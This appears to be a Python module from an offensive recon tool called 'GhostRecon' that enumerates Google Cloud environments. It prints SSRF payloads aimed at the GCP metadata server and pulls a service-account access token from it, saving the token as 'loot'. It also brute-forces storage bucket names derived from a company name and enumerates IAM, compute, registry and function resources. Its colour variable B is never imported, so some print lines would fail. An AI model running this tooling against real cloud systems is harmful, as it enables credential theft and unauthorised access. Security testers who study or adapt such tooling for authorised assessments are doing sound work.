# -*- coding: utf-8 -*-
"""
gcp_enum.py — GhostRecon
GCP: metadata endpoint, IAM, Cloud Storage, GCR, Compute.
"""

import re
import json
import urllib.request
from pathlib import Path
from modules.output.ui import (
    section, info, ok, warn, err, found, tip, print_module_banner,
    print_menu, ask_choice, ask_string, ask_yes_no, pause,
    C, Y, G, R, M, W, BOLD, RST, DIM
)
from modules.output.utils import run, run_live, save_output, tool_ok, now_ts


def menu_gcp(session, jobs=None):
    target_ip = session.active_ip
    out_dir   = session.out_dir
    db        = session.db

    print_module_banner(
        "GCP CLOUD ENUMERATION",
        f"GhostRecon · target: {target_ip}",
        color=C
    )

    opts = [
        ("GCP Metadata (SSRF)",      "metadata.google.internal — SA token",    "new"),
        ("gcloud CLI enum",          "Projects, IAM, resources via gcloud",     "new"),
        ("Cloud Storage buckets",    "GCS bucket pubblici",                     "new"),
        ("IAM enum",                 "Service accounts, roles, bindings",       "new"),
        ("Compute Engine enum",      "VM instances, firewall rules",            "new"),
        ("GCR — Container Registry", "Docker images esposte",                  "new"),
        ("Cloud Functions enum",     "Funzioni serverless",                    "new"),
        ("GCP tools tips",           "GCPBucketBrute, GCPwn, ScoutSuite",      "new"),
        ("GCS bucket brute",         "Brute force nomi bucket GCS",             "new"),
    ]

    while True:
        print_menu("GCP ENUM", opts, back=True)
        choice = ask_choice("Selezione", len(opts))
        if choice == 0:
            break
        elif choice == 1:
            _gcp_metadata(target_ip, out_dir, db)
        elif choice == 2:
            _gcloud_enum(out_dir, db)
        elif choice == 3:
            _gcs_enum(out_dir, db)
        elif choice == 4:
            _gcp_iam(out_dir, db)
        elif choice == 5:
            _gce_enum(out_dir, db)
        elif choice == 6:
            _gcr_enum(out_dir, db)
        elif choice == 7:
            _cloud_functions(out_dir, db)
        elif choice == 8:
            _gcp_tools_tips()
        elif choice == 9:
            _gcs_brute(out_dir, db)
        pause()


def _gcloud_cmd(cmd: str, out_dir: Path, fname: str, timeout=60) -> str:
    full_cmd = f"gcloud {cmd} --format=json 2>&1"
    info(f"Comando: {Y}gcloud {cmd}{RST}")
    out, _ = run_live(full_cmd, timeout=timeout)
    if fname:
        save_output(out_dir, fname, out)
    return out


def _gcp_metadata(target_ip, out_dir, db):
    section("GCP Metadata Server (SSRF)")
    tip("Header obbligatorio: Metadata-Flavor: Google")
    base = "http://metadata.google.internal/computeMetadata/v1"

    endpoints = [
        f"{base}/instance/",
        f"{base}/instance/service-accounts/",
        f"{base}/instance/service-accounts/default/token",
        f"{base}/instance/service-accounts/default/email",
        f"{base}/instance/service-accounts/default/scopes",
        f"{base}/project/project-id",
        f"{base}/project/numeric-project-id",
        f"{base}/instance/attributes/",
        f"{base}/instance/attributes/startup-script",
        f"{base}/instance/attributes/ssh-keys",
    ]

    print(f"\n  {B}GCP Metadata endpoints (con header Metadata-Flavor: Google):{RST}\n")
    for ep in endpoints:
        print(f"  {Y}>{RST} curl -s -H 'Metadata-Flavor: Google' '{C}{ep}{RST}'")

    print(f"\n  {B}SSRF test payload:{RST}")
    payloads = [
        "http://metadata.google.internal/",
        "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    ]
    for p in payloads:
        print(f"  {DIM}{p}{RST}")

    if ask_yes_no("Tentare accesso diretto IMDS (solo su GCE VM)?", default=False):
        try:
            url = f"{base}/instance/service-accounts/default/token"
            req = urllib.request.Request(url, headers={"Metadata-Flavor": "Google"})
            with urllib.request.urlopen(req, timeout=3) as resp:
                data = json.loads(resp.read())
                found("GCP metadata accessibile!")
                ok(f"  Token: {data.get('access_token','?')[:30]}...")
                ok(f"  Expires: {data.get('expires_in','?')} sec")
                save_output(out_dir, "gcp_metadata_token.json", json.dumps(data, indent=2))
                if db:
                    db.add_loot("gcp_token", "service_account_token",
                                content=json.dumps(data), host_ip=target_ip)
        except Exception as e:
            info(f"Metadata non accessibile: {e}")


def _gcloud_enum(out_dir, db):
    section("gcloud CLI — Account + Projects")
    if not tool_ok("gcloud"):
        warn("gcloud CLI non trovato.")
        tip("Installa: https://cloud.google.com/sdk/docs/install")
        return
    out = _gcloud_cmd("config list", out_dir, "gcp_config.json")
    _gcloud_cmd("projects list", out_dir, "gcp_projects.json")
    _gcloud_cmd("auth list", out_dir, "gcp_auth.json")
    ok("Config gcloud dumpata.")


def _gcs_enum(out_dir, db):
    section("GCS Cloud Storage")
    if not tool_ok("gsutil"):
        warn("gsutil non trovato (incluso in gcloud SDK).")
        return

    # Lista bucket accessibili
    out, _ = run_live("gsutil ls 2>&1", timeout=30)
    save_output(out_dir, "gcp_gcs_buckets.txt", out)
    buckets = re.findall(r"gs://([^\n/]+)", out)
    if buckets:
        found(f"Bucket GCS trovati: {len(buckets)}")
        for b in buckets:
            ok(f"  {Y}gs://{b}{RST}")
            # IAM del bucket
            acl_out, _, _ = run(f"gsutil iam get gs://{b} 2>&1", timeout=15)
            if "allUsers" in acl_out or "allAuthenticatedUsers" in acl_out:
                from modules.output.ui import alert_high
                alert_high(f"GCS bucket pubblico!", f"gs://{b}")
                if db:
                    db.add_vuln("gcp", f"Public GCS Bucket: {b}", cvss=7.5)


def _gcp_iam(out_dir, db):
    section("GCP IAM Enumeration")
    if not tool_ok("gcloud"):
        return
    project = ask_string("Project ID", allow_empty=True)
    proj_flag = f"--project {project}" if project else ""
    cmds = [
        (f"iam service-accounts list {proj_flag}",           "gcp_iam_sa.json"),
        (f"projects get-iam-policy {project}",               "gcp_iam_policy.json"),
        (f"iam roles list --project {project}",              "gcp_iam_roles.json"),
    ]
    for cmd, fname in cmds:
        _gcloud_cmd(cmd, out_dir, fname, timeout=30)


def _gce_enum(out_dir, db):
    section("GCE Compute Engine")
    if not tool_ok("gcloud"):
        return
    _gcloud_cmd("compute instances list", out_dir, "gcp_compute_instances.json", timeout=30)
    _gcloud_cmd("compute firewall-rules list", out_dir, "gcp_firewall.json", timeout=30)
    _gcloud_cmd("compute networks list", out_dir, "gcp_networks.json", timeout=30)
    tip("Controlla regole firewall con 0.0.0.0/0 su porte critiche")


def _gcr_enum(out_dir, db):
    section("GCR — Container Registry")
    tip("URL pattern: gcr.io/PROJECT-ID/IMAGE")
    project = ask_string("Project ID", allow_empty=True)

    if project:
        url = f"https://gcr.io/v2/{project}/tags/list"
        print(f"\n  {B}Endpoint GCR:{RST}")
        print(f"  {DIM}curl -s https://gcr.io/v2/{project}/tags/list{RST}")
        try:
            with urllib.request.urlopen(url, timeout=5) as resp:
                data = json.loads(resp.read())
                tags = data.get("tags", [])
                if tags:
                    found(f"GCR images trovate: {tags}")
        except urllib.error.HTTPError as e:
            if e.code == 401:
                info("GCR richiede autenticazione")
        except Exception:
            pass

    tip("Scan vulnerabilità: trivy image gcr.io/PROJECT/IMAGE")


def _cloud_functions(out_dir, db):
    section("GCP Cloud Functions")
    if not tool_ok("gcloud"):
        return
    _gcloud_cmd("functions list", out_dir, "gcp_functions.json", timeout=30)
    tip("Controlla funzioni con trigger HTTP pubblico (unauthenticated)")


def _gcp_tools_tips():
    section("GCP Red Team Tools")
    tools = [
        ("GCPBucketBrute",   "pip install gcpbucketbrute",      "Brute force nomi bucket GCS"),
        ("GCPwn",            "https://github.com/dxa4481/GCPwn","Privilege escalation framework"),
        ("ScoutSuite",       "pip install scoutsuite\nscout gcp","Multi-cloud audit"),
        ("Hayat",            "https://github.com/DenizParlak/hayat", "GCP IAM enum"),
        ("gcp_scanner",      "https://github.com/google/gcp_scanner", "Scanner ufficiale Google"),
    ]
    print(f"\n  {B}Tool specializzati GCP:{RST}\n")
    for name, install, desc in tools:
        print(f"  {Y}▶ {W}{name}{RST}")
        for c in install.split("\n"):
            print(f"    {DIM}{c}{RST}")
        print(f"    {desc}\n")


def _gcs_brute(out_dir, db):
    section("GCS Bucket Name Brute Force")
    company = ask_string("Nome azienda/target")
    patterns = [
        company, f"{company}-dev", f"{company}-prod",
        f"{company}-backup", f"{company}-data", f"{company}-assets",
        f"{company}_storage", f"{company}.appspot.com",
    ]
    print(f"\n  {B}Testing {len(patterns)} bucket names:{RST}")
    for name in patterns:
        url = f"https://storage.googleapis.com/{name}/"
        try:
            with urllib.request.urlopen(url, timeout=3) as resp:
                found(f"GCS bucket pubblico: {C}{name}{RST}")
                if db:
                    db.add_vuln("gcp", f"Public GCS Bucket: {name}", cvss=7.5)
        except urllib.error.HTTPError as e:
            if e.code in (403, 400):
                ok(f"  {Y}{name}{RST} → esiste (access denied)")
        except Exception:
            pass
